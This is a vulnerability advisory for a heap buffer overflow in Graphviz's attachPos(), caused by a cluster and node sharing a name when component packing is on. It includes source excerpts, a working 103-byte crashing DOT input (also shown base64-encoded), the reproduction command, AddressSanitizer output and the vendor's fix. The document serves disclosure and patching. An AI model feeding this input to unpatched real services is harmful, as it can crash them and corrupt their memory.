# Graphviz: Heap Buffer Overflow in `attachPos()` via Cluster and Node Name Collision in `deriveClusters()`

- **Advisory ID:** MCSAID-2025-032
- **CVE ID:** [CVE-2025-71496](https://www.cve.org/CVERecord?id=CVE-2025-71496)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Heap out-of-bounds write leading to denial of service and potential memory corruption
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains a heap buffer overflow that is reachable when a graph is laid out with component packing (`pack` or `packmode` set). To split the graph into connected components, the pack library builds a derived graph in which every top-level cluster is represented by one node. `deriveClusters()` (`lib/pack/ccomps.c`) creates that node under the name of the cluster. If the graph also contains an ordinary node with the same name, the existing node is reused instead of a new one being created, and the component bookkeeping becomes inconsistent. As a result, `attachPos()` (`lib/dotgen/dotinit.c`) later stores position data through an object that does not have a node layout record, writing 8 bytes outside a heap allocation.

A 103-byte DOT file triggers the write. It crashes `dot` and applications that use `libgvc` and can corrupt heap memory.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can cause 8-byte writes outside the bounds of a heap allocation. The written values are a freshly allocated pointer and position values derived from the layout, and the location depends on the heap layout rather than directly on attacker-chosen offsets. The practical consequences are a crash (denial of service) or heap memory corruption, with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The graph itself enables component packing through the `packmode` (or `pack`) attribute and only needs a cluster whose name is also used for a node. The smallest reproducer is 103 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`deriveClusters()` creates the representative of a cluster in the derived graph `dg` with `agnode(dg, name, 1)`, using the name of the cluster subgraph:

`lib/pack/ccomps.c` ([Graphviz 16.1.0, lines 262–271](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/pack/ccomps.c#L262-L271)):

```c
static void deriveClusters(Agraph_t *dg, Agraph_t *g) {
  Agraph_t *subg;
  Agnode_t *dn;
  Agnode_t *n;

  for (subg = agfstsubg(g); subg; subg = agnxtsubg(subg)) {
    if (is_a_cluster(subg)) {
      dn = agnode(dg, agnameof(subg), 1);
      agbindrec(dn, NRECNAME, sizeof(ccgnodeinfo_t), true);
      clustOf(dn) = subg;
```

`agnode()` with the create flag returns an existing node when one with the given name is already present. Ordinary nodes are represented in the same derived graph under their own names. A cluster named like an ordinary node (in the reproducer both a node and a subgraph are called `cluster0b0`) therefore shares one derived node with it, although the per-node record can only refer to either a cluster or a node. The connected components computed from the derived graph are then built on inconsistent bookkeeping.

When the components are laid out and packed, `attachPos()` allocates and fills the position array of every node of the graph:

`lib/dotgen/dotinit.c` ([Graphviz 16.1.0, lines 358–371](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/dotinit.c#L358-L371)):

```c
/* the packing library assumes all units are in inches stored in ND_pos, so we
 * have to copy the position info there.
 */
static void
attachPos (Agraph_t* g)
{
    node_t* np;

    for (np = agfstnode(g); np; np = agnxtnode(g, np)) {
        ND_pos(np) = gv_calloc(2, sizeof(double));
        ND_pos(np)[0] = PS2INCH(ND_coord(np).x);
        ND_pos(np)[1] = PS2INCH(ND_coord(np).y);
    }
}
```

`ND_pos(np)` is a field of the node's layout record (`Agnodeinfo_t`). The sanitizer output below shows that, for a node of an affected component, this access does not hit a node layout record: the 8-byte store lands outside a much smaller heap object. We did not trace the exact path from the name collision to that node; the upstream changelog describes the outcome as a "potential heap overrun by name collision with ordinary nodes".

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_28.dot`, reported in [#2768](https://gitlab.com/graphviz/graphviz/-/issues/2768)):

```dot
graph{graph[0=0packmode=array 0=0][0=0]{0[0=0]{0[0=0]}}cluster0b0{{0[0=0]}}subgraph cluster0b0{h[0=0]}}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_28.dot <<'EOF'
Z3JhcGh7Z3JhcGhbMD0wcGFja21vZGU9YXJyYXkgMD0wXVswPTBdezBbMD0wXXswWzA9MF19fWNs
dXN0ZXIwYjB7ezBbMD0wXX19c3ViZ3JhcGggY2x1c3RlcjBiMHtoWzA9MF19fQ==
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_28.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '0p' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_28.dot splits into two tokens
=================================================================
==2019198==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x503000000ab0 at pc 0x5b8c96492343 bp 0x7ffd025746d0 sp 0x7ffd025746c0
WRITE of size 8 at 0x503000000ab0 thread T0
    #0 0x5b8c96492342 in attachPos /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:361
    #1 0x5b8c96492342 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:484
    #2 0x5b8c96492342 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #3 0x5b8c965c5408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #4 0x5b8c9648e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #5 0x7cb07662a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #6 0x7cb07662a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #7 0x5b8c9648e604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x503000000ab0 is located 11 bytes after 21-byte region [0x503000000a90,0x503000000aa5)
allocated by thread T0 here:
    #0 0x7cb0772fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x5b8c966fa649 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x5b8c966fa649 in agstrdup_internal /htp/graphviz/graphviz-git/lib/cgraph/refstr.c:376
    #3 0x5b8c966fa9d0 in agstrdup_text /htp/graphviz/graphviz-git/lib/cgraph/refstr.c:392
    #4 0x5b8c966faa3a in agstrdup /htp/graphviz/graphviz-git/lib/cgraph/refstr.c:412
    #5 0x5b8c966f938b in agbindrec /htp/graphviz/graphviz-git/lib/cgraph/rec.c:100
    #6 0x5b8c965c51de in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:59
    #7 0x5b8c9648e834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #8 0x7cb07662a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #9 0x7cb07662a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #10 0x5b8c9648e604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:361 in attachPos
==2019198==ABORTING
```

The 8-byte write lands 11 bytes behind a 21-byte string allocated by `agbindrec()` when the layout started, which is consistent with `attachPos()` operating on a node without a valid node layout record. In #2769 the same statement writes to memory directly behind a 32-byte block that had already been freed.

### Additional reproducers

Both reports are tracked under this CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2768](https://gitlab.com/graphviz/graphviz/-/issues/2768) | `heap-buffer-overflow lib/dotgen/dotinit.c:361 in attachPos` |
| [#2769](https://gitlab.com/graphviz/graphviz/-/issues/2769) | `heap-buffer-overflow lib/dotgen/dotinit.c:361 in attachPos` |

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix creates the cluster representatives as anonymous nodes, so they can no longer collide with the name of an ordinary node:

```diff
--- a/lib/pack/ccomps.c
+++ b/lib/pack/ccomps.c
@@ -266,7 +266,7 @@ static void deriveClusters(Agraph_t *dg, Agraph_t *g) {
 
   for (subg = agfstsubg(g); subg; subg = agnxtsubg(subg)) {
     if (is_a_cluster(subg)) {
-      dn = agnode(dg, agnameof(subg), 1);
+      dn = agnode(dg, NULL, 1);
       agbindrec(dn, NRECNAME, sizeof(ccgnodeinfo_t), true);
       clustOf(dn) = subg;
       for (n = agfstnode(subg); n; n = agnxtnode(subg, n)) {
@@ -274,7 +274,7 @@ static void deriveClusters(Agraph_t *dg, Agraph_t *g) {
           fprintf(stderr,
                   "Error: node \"%s\" belongs to two non-nested clusters "
                   "\"%s\" and \"%s\"\n",
-                  agnameof(n), agnameof(subg), agnameof(dnodeOf(n)));
+                  agnameof(n), agnameof(subg), agnameof(clustOf(dnodeOf(n))));
         }
         dnodeSet(n, dn);
       }
```

The 16.1.1 changelog lists it as: "Cluster representatives in the derived graph are now anonymous nodes, preventing a potential heap overrun by name collision with ordinary nodes. #2768, #2769".

- Upstream fix: [`8ae4fd0a988a`](https://gitlab.com/graphviz/graphviz/-/commit/8ae4fd0a988a3602dad439b71ce6104edafdd961) – pack: make cluster representatives in derived graph anonymous
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2768, #2769)
- 2026-09-10 – Fix committed upstream (`8ae4fd0a`); issues #2768, #2769 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71496 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2768 – AddressSanitizer: heap-buffer-overflow lib/dotgen/dotinit.c:361 in attachPos](https://gitlab.com/graphviz/graphviz/-/issues/2768)
- GitLab issue: [#2769 – AddressSanitizer: heap-buffer-overflow lib/dotgen/dotinit.c:361 in attachPos](https://gitlab.com/graphviz/graphviz/-/issues/2769)
- Upstream fix: [pack: make cluster representatives in derived graph anonymous](https://gitlab.com/graphviz/graphviz/-/commit/8ae4fd0a988a3602dad439b71ce6104edafdd961)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71496](https://www.cve.org/CVERecord?id=CVE-2025-71496)
- VulnCheck advisory: [Graphviz before 16.1.1 Heap Buffer Overflow via deriveClusters in attachPos](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-heap-buffer-overflow-via-deriveclusters-in-attachpos)
- Marlink Cyber Security Advisory: [MCSAID-2025-032](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-032-graphviz-heap-buffer-overflow-deriveclusters-attachpos.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
